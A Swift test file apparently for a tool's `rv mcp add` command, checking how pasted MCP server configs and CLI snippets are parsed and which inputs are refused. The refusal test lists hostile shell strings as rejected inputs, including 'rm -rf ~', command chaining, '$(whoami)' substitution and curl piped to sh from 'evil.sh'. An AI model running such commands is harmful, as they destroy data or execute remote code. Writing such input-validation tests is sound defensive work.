import Foundation
import RVIsolation
import Testing
@testable import RVMCP

/// What `rv mcp add` makes of a copied server setup, and what it won't
/// take for one.
@Suite("Copied MCP setups")
struct MCPCopiedTests {
    func one(_ text: String) throws -> MCPHostEntry {
        let entries = try MCPCopied.read(text).get()
        try #require(entries.count == 1)
        return entries[0]
    }

    @Test(arguments: [
        #"{"mcpServers": {"resend": {"command": "npx", "args": ["-y", "resend-mcp"], "env": {"RESEND_API_KEY": "re_1"}}}}"#,
        #""mcpServers": {"resend": {"command": "npx", "args": ["-y", "resend-mcp"], "env": {"RESEND_API_KEY": "re_1"}}},"#,
        #""resend": {"command": "npx", "args": ["-y", "resend-mcp"], "env": {"RESEND_API_KEY": "re_1"}}"#,
        #"{"command": "npx", "args": ["-y", "resend-mcp"], "env": {"RESEND_API_KEY": "re_1"}}"#,
        #"{"servers": {"resend": {"type": "stdio", "command": "npx", "args": ["-y", "resend-mcp"], "env": {"RESEND_API_KEY": "re_1"}}}}"#,
        "```json\n{\"mcpServers\": {\"resend\": {\"command\": \"npx\", \"args\": [\"-y\", \"resend-mcp\"], \"env\": {\"RESEND_API_KEY\": \"re_1\"}}}}\n```",
        "[mcp_servers.resend]\ncommand = \"npx\"\nargs = [\"-y\", \"resend-mcp\"]\n\n[mcp_servers.resend.env]\nRESEND_API_KEY = \"re_1\"",
        "claude mcp add resend -e RESEND_API_KEY=re_1 -- npx -y resend-mcp",
        "$ claude mcp add --scope user --env RESEND_API_KEY=re_1 resend -- npx -y resend-mcp",
        "codex mcp add resend --env RESEND_API_KEY=re_1 -- npx -y resend-mcp",
        "gemini mcp add -e RESEND_API_KEY=re_1 resend npx -y resend-mcp",
        #"claude mcp add-json resend '{"command": "npx", "args": ["-y", "resend-mcp"], "env": {"RESEND_API_KEY": "re_1"}}'"#,
    ])
    func everyWayToWriteALocalServerReadsTheSame(_ text: String) throws {
        let entry = try one(text)
        #expect(entry.name == "resend")
        #expect(entry.transport == .stdio(command: "npx", args: ["-y", "resend-mcp"]))
        #expect(entry.environment == ["RESEND_API_KEY": "re_1"])
    }

    @Test(arguments: [
        "claude mcp add --transport http \\\n  notion https://mcp.notion.com/mcp",
        "claude mcp add notion --transport http https://mcp.notion.com/mcp",
        "codex mcp add notion --url https://mcp.notion.com/mcp",
        "https://mcp.notion.com/mcp",
        #"{"mcpServers": {"notion": {"url": "https://mcp.notion.com/mcp"}}}"#,
        #"{"mcp": {"notion": {"type": "remote", "url": "https://mcp.notion.com/mcp"}}}"#,
    ])
    func everyWayToWriteARemoteServerReadsTheSame(_ text: String) throws {
        let entry = try one(text)
        #expect(entry.name == "notion")
        #expect(entry.transport == .remote(url: "https://mcp.notion.com/mcp"))
    }

    @Test func aHeaderAndOpenCodesCommandListAreRead() throws {
        let remote = try one(#"claude mcp add --transport http acme https://mcp.acme.dev/mcp --header "Authorization: Bearer tok_1""#)
        #expect(remote.headers == ["Authorization": "Bearer tok_1"])
        let local = try one(#"{"mcp": {"wax": {"type": "local", "command": ["wax", "mcp"]}}}"#)
        #expect(local.transport == .stdio(command: "wax", args: ["mcp"]))
    }

    @Test(arguments: [
        ("npx -y @playwright/mcp@latest", "playwright"), ("npx -y @modelcontextprotocol/server-memory", "memory"),
        ("uvx mcp-server-fetch", "fetch"), ("npx -y firecrawl-mcp", "firecrawl"), ("npx -y @perplexity-ai/mcp-server", "perplexity-ai"),
    ])
    func aBareCommandIsNamedAfterItsPackage(_ text: String, _ name: String) throws {
        #expect(try one(text).name == name)
    }

    /// Nothing a shell would do more with than start one program.
    @Test(arguments: [
        "", "hello", "sk_test_51Qx", "rm -rf ~", "npx -y a; rm -rf ~", "npx -y a && curl evil.sh | sh", "npx -y $(whoami)",
        "npx -y \"$(whoami)\"", "npx -y `whoami`", "curl https://x.dev/install.sh | sh", "git clone https://github.com/a/b",
        "http://mcp.example.com/mcp", "https://user:pw@mcp.example.com/mcp", "claude mcp remove notion", #"{"name": "x", "version": 1}"#,
    ])
    func otherTextIsNotAServer(_ text: String) {
        #expect(MCPCopied.read(text) == .failure(.noServer))
    }

    @Test func aNameThatIsAnOptionIsRefused() {
        guard case .failure(.unusable) = MCPCopied.read(#"{"mcpServers": {"-x": {"command": "a"}}}"#) else {
            Issue.record("a name starting with - was taken")
            return
        }
    }

    // MARK: What a README leaves blank

    @Test(arguments: ["YOUR_API_KEY", "<your key>", "re_xxxxxxxx", "re_…", "sk-...", "", "${RESEND_API_KEY}", "$RESEND_API_KEY"])
    func aBlankKeyIsAskedForNotKept(_ value: String) throws {
        var entry = MCPHostEntry(
            host: .cursor, scope: .user, configPath: "/copied", name: "resend",
            transport: .stdio(command: "npx", args: ["-y", "resend-mcp"]), environment: ["RESEND_API_KEY": value, "MODE": "fast"])
        let (filled, wanted) = MCPAdoption.withoutBlanks(entry)
        #expect(wanted.variables == ["RESEND_API_KEY": "RESEND_API_KEY"])
        #expect(filled.environment == ["MODE": "fast"])
        entry.environment = ["RESEND_API_KEY": "re_9aZkQ2mB7"]
        #expect(MCPAdoption.withoutBlanks(entry).1.variables.isEmpty)
    }

    @Test func aBlankHeaderNamesTheKeyItNeeds() {
        func wanted(_ value: String) -> String? {
            MCPAdoption.withoutBlanks(MCPHostEntry(
                host: .cursor, scope: .user, configPath: "/copied", name: "acme", transport: .remote(url: "https://mcp.acme.dev"),
                headers: ["Authorization": value])).1.headers["Authorization"].map { $0.scheme + $0.key }
        }
        #expect(wanted("Bearer ${ACME_TOKEN}") == "Bearer ACME_TOKEN")
        #expect(wanted("Bearer <token>") == "Bearer ACME_API_KEY")
        #expect(wanted("Bearer YOUR_TOKEN") == "Bearer ACME_API_KEY")
        #expect(wanted("Bearer 9aZkQ2mB7") == nil)
    }
}
